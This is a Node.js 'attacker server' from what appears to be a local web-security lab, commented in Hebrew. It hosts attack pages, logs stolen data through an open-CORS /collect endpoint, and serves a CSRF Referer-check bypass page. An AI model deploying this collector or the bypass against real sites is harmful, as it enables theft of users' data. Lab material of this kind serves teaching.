// שרת התוקף - סביבה נפרדת המארחת את דפי התקיפה וקולטת מידע גנוב.
// רץ על http://localhost:4000 (מקור שונה מהאפליקציה שעל פורט 3000).
// נכתב ב-Node בלבד, ללא תלויות, כדי שלא יידרש npm install.

const http = require("http");
const fs = require("fs");
const path = require("path");

const PORT = 4000;
const PUBLIC_DIR = path.join(__dirname, "public");
const LOG_FILE = path.join(__dirname, "stolen.log");

const MIME = {
  ".html": "text/html; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",
  ".css": "text/css; charset=utf-8"
};

// כותב שורה ליומן המידע הגנוב וגם למסוף, כדי שרואים בזמן אמת.
function logStolen(label, data, req) {
  const line = `[${new Date().toISOString()}] ${label} | from ${req.socket.remoteAddress} | ${data}\n`;
  fs.appendFileSync(LOG_FILE, line);
  console.log("STOLEN >>", label, "::", data);
}

const server = http.createServer((req, res) => {
  const url = new URL(req.url, `http://localhost:${PORT}`);
  const pathname = url.pathname;

  // נקודת קליטה לכל המידע הגנוב (XSS/CORS). מאשרת כל מקור כדי שלא תיחסם.
  if (pathname === "/collect") {
    res.setHeader("Access-Control-Allow-Origin", "*");
    const payload = url.searchParams.get("data") || url.searchParams.get("c") || "(ריק)";
    logStolen(url.searchParams.get("label") || "collect", payload, req);
    res.writeHead(200, { "Content-Type": "text/plain" });
    return res.end("ok");
  }

  // טריק לעקיפת הגנת ה-Referer הנאיבית (שלב ב' של CSRF):
  // כל נתיב שמכיל "localhost:3000" מגיש את דף העקיפה.
  if (pathname.includes("localhost:3000")) {
    return serveFile(res, path.join(PUBLIC_DIR, "csrf-bypass.html"));
  }

  // הגשת קבצים סטטיים מתוך public, עם index.html כברירת מחדל.
  let rel = pathname === "/" ? "/index.html" : pathname;
  const filePath = path.join(PUBLIC_DIR, path.normalize(rel));
  if (!filePath.startsWith(PUBLIC_DIR)) {
    res.writeHead(403);
    return res.end("forbidden");
  }
  serveFile(res, filePath);
});

function serveFile(res, filePath) {
  fs.readFile(filePath, (err, content) => {
    if (err) {
      res.writeHead(404, { "Content-Type": "text/plain; charset=utf-8" });
      return res.end("404 - הדף לא נמצא בשרת התוקף");
    }
    res.writeHead(200, { "Content-Type": MIME[path.extname(filePath)] || "text/plain" });
    res.end(content);
  });
}

server.listen(PORT, () => {
  console.log(`Attacker server running at http://localhost:${PORT}`);
  console.log(`Stolen data is logged to: ${LOG_FILE}`);
});
